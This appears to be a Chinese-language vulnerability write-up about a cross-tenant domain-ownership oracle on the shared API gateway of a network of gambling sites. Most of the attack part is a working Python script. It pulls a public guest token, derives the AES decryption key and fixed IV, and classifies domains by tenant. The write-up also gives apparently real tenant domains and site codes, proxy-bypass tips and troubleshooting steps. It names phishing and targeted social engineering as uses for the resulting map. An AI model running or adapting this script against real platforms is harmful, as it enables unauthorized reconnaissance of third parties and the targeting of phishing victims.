# /hall/api/domain/lobby/domainMatch 三档域名归属 oracle（零凭据，跨租户）

## 一句话
`GET /hall/api/domain/lobby/domainMatch?subDomain=<候选域名>` 仅凭站点公开下发的 guest token 即可返回：
`result=3` 本站自有域 / `result=2` 同平台其他租户域 / `result=1` 外部未知域。
三档字节级可分、稳定复现、无频控，可零成本把任意候选域名分类，进而批量构建「品牌域 ↔ 站点号/租户」映射表。

## 前置条件
- 目标是同族博彩站群的 `/hall/api` 后端网关（响应头带 `X-Env-backcenter-biz-domain`，body 为 AES 密文）
- 零账号 / 零 Cookie；唯一身份材料是 `POST /hall/api/gohal/getSysInfo` 公开下发的 **guest token**
- python3 + pycryptodome（解响应密文）
- **必须直连**：`requests(trust_env=False)` 或 `curl --noproxy '*'`（平台 mitm 代理会给出全阴性假结论）
- 需要完整设备头族：`siteCode` / `domain` / `platformType:5` / `currency:CNY` / `language:zh-CN` / `x-data-mode: plain`

## 复现

```python
import hashlib, json, base64
import requests
from Crypto.Cipher import AES

BASE = "https://<api_domain>"      # 同后端网关，不是主站前端域
SC   = "<siteCode>"
MAIN = "<主站域名>"

H = {
    "siteCode": SC, "domain": MAIN, "platformType": "5",
    "currency": "CNY", "language": "zh-CN", "x-data-mode": "plain",
    "Content-Type": "application/json",
}
s = requests.Session(); s.trust_env = False

# 0) 取公开 guest token（不是身份，仅用于派生解密密钥）
r = s.post(f"{BASE}/hall/api/gohal/getSysInfo", headers=H, json={}, verify=False)
token = r.json()["data"]["token"]

k1  = hashlib.md5((token + hashlib.md5(token.encode()).hexdigest()).encode()).hexdigest()[2:18]
IV  = b"5421698523412578"

def dec(b64):
    raw = base64.b64decode(b64)
    pt  = AES.new(k1.encode(), AES.MODE_CBC, IV).decrypt(raw)
    return json.loads(pt.rstrip(b"\x00").decode("utf-8", "ignore"))

# 1) 三档取样（每档只换 subDomain 一个变量）
for dom in ["<本站主域>", "<他租户品牌域>", "example.com"]:
    hh = dict(H); hh["token"] = token
    r = s.get(f"{BASE}/hall/api/domain/lobby/domainMatch",
              headers=hh, params={"subDomain": dom}, verify=False)
    print(dom, r.status_code, len(r.content), dec(r.text)["data"]["result"])
```

## 三档判据（每档复打 3 次结果恒定）

```json
{"code":1,"msg":"success","data":{"result":N,"blockMatchFailed":false,"openOriginEnabled":false},"version":"v2.12.0"}
```

| result | 含义 | 实测样本 |
|--------|------|----------|
| **3** | 本站自有域 | 本租户 9 个 api_domain 中 8 个命中 3 + 主域 = 3 |
| **2** | 同平台**其他租户**域（跨租户归属泄露） | dd3600.com(siteCode 3975) / 2552dl.com(1260) / jjuynbr.top(30036) / pk177.win(2860) / 5r.game(3120) 共 6/6 |
| **1** | 外部未知域 | baidu.com / google.com / github.com / cloudflare.com / apple.com + 10 个随机生成域 + 平台根域 iiwux.com 全 =1 |

## 匹配语义（证明是域表精确串比对，不是 DNS/取址）

以下全部 = 1（都不命中）：
`x.dd3600.com`（子域）· `dd3600.com.`（尾点）· `DD3600.COM`（大小写）· `dd3600.com:443`（带端口）
`https://dd3600.com`（带 scheme）· `.dd3600.com` · `dd3600` · `dd3600.co` · `notdd3600.com` · `dd3600.com.evil.top` · `sub.<本站主域>`

⇒ 不做后缀匹配、不做大小写归一、不剥 scheme/端口。

**延迟判据（排除 SSRF）**：可解析域(0.253s) / NXDOMAIN(0.239s) / 不可达 IP 字面量 10.255.255.1(0.252s) / 本站域(0.249s)，
各 5 轮中位数全部落在 0.239~0.253s ⇒ 服务端既不 DNS 解析也不发起网络连接。

## 证伪条件（缺一不可）
1. **网关通配检查**：`GET /hall/api/domain/lobby/<同前缀随机 action>` → 必须 **404 / 9B / text/plain "Not Found" / 无 x-env-* 头**。
   若随机 action 也回 200 且带 result 字段 ⇒ 网关通配，本条作废。
2. **外部域阴性**：若外部域也返回 2/3 ⇒ 域表判定不成立。
3. **稳定性**：同域连打三次 result 漂移 ⇒ 非稳定 oracle。

## 影响边界（如实，不夸大）
- 该叶**不返回任何 PII、凭据或业务数据**，只回答「这个域名是否属于本平台、属于本站还是他站」。
- 真实价值：把任意候选域名零成本分类，批量构建「品牌域 ↔ 站点号/租户」映射表
  （本例用它把 8 个 api_domain 归入本站、6 个外部品牌域归入他租户），为仿冒/钓鱼与定向社工提供精准目标清单。
- 故定 **low**；全程未做任何写操作。
- **附带阴性结论**：本条同时否证了「domainMatch 是 SSRF / 会回源」的假设（延迟 + 精确串比对双重证据）。

## 常见失败原因
1. 打了**主站前端域**而不是**同后端 api_domain** → SPA 404 / 310B 假阴性
2. 没有 guest token（或 token 过期）→ 解密失败/返回码异常；重新取 getSysInfo
3. 密钥派生写错：`k1 = md5(token + md5(token))[2:18]`（**注意中间的 md5 是 hex 字符串再拼接**），IV 为固定 `5421698523412578`
4. 响应没解密就肉眼看 → 全是密文，误判「不可用」
5. 走了代理 → TLS/响应被改写，三档全同形

## 产物/证据形态
原始收发可落 JSONL（每档一行：subDomain / HTTP 码 / 字节数 / 解密后 result），
判读时以「字节数 + 解密后 result」双轨对照，避免只看 HTTP 200 被骗（本族网关 HTTP 恒 200）。